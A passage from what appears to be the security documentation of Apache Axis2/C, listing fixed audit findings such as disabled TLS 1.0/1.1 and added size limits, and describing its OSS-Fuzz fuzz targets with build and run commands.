| MEDIUM | `libxml2_reader_wrapper.c` | Missing error check for `xmlTextReaderDepth()` | ✅ Fixed |
| MEDIUM | `libxml2_reader_wrapper.c` | Error messages missing source context | ✅ Fixed |
| MEDIUM | `ssl_utils.c` | TLS 1.0/1.1 enabled | ✅ Fixed (disabled) |
| MEDIUM | `ssl_utils.c` | No explicit cipher suite config | ✅ Fixed |
| MEDIUM | `axis2_json_reader.c` | HTTP/2 stream missing size limit | ✅ Fixed |
| MEDIUM | `http_client.c` | INT_MAX check for size_t to int conversion | ✅ Fixed |

### Recommendations Implemented
1. TLS 1.2+ required (TLS 1.0/1.1 completely disabled)
2. Strong cipher suites configured (AEAD with forward secrecy)
3. JSON payload size limits enforced in HTTP/2 streaming mode
4. Improved error messages include source context for debugging

## OSS-Fuzz Integration

Apache Axis2/C includes comprehensive fuzz testing infrastructure for integration with [OSS-Fuzz](https://github.com/google/oss-fuzz), Google's continuous fuzzing service for open source projects.

### Fuzz Targets

| Target | Component | Security Focus |
|--------|-----------|----------------|
| `fuzz_xml_parser.c` | Guththila XML parser | XXE, XML bombs, buffer overflows |
| `fuzz_json_parser.c` | HTTP/2 JSON (json-c) | CVE-2020-12762, integer overflows |
| `fuzz_json_reader.c` | HTTP/1.1 JSON (AXIOM) | JSON→AXIOM conversion bugs |
| `fuzz_http_header.c` | HTTP header parsing | Header injection, buffer overflows |
| `fuzz_url_parser.c` | URL parsing | SSRF, malformed URL handling |

### Quick Start

```bash
cd /path/to/oss-fuzz
sudo python3 infra/helper.py build_fuzzers --sanitizer address axis2c /path/to/axis-axis2-c-core
sudo python3 infra/helper.py run_fuzzer axis2c fuzz_xml_parser -- -max_total_time=60
```

### Documentation

For complete setup instructions, build details, and troubleshooting:

- **[OSS-FUZZ.md](OSS-FUZZ.md)** - Comprehensive fuzzing guide
- **[JSON_HTTP11_VS_HTTP2.md](JSON_HTTP11_VS_HTTP2.md)** - JSON fuzzer architecture details
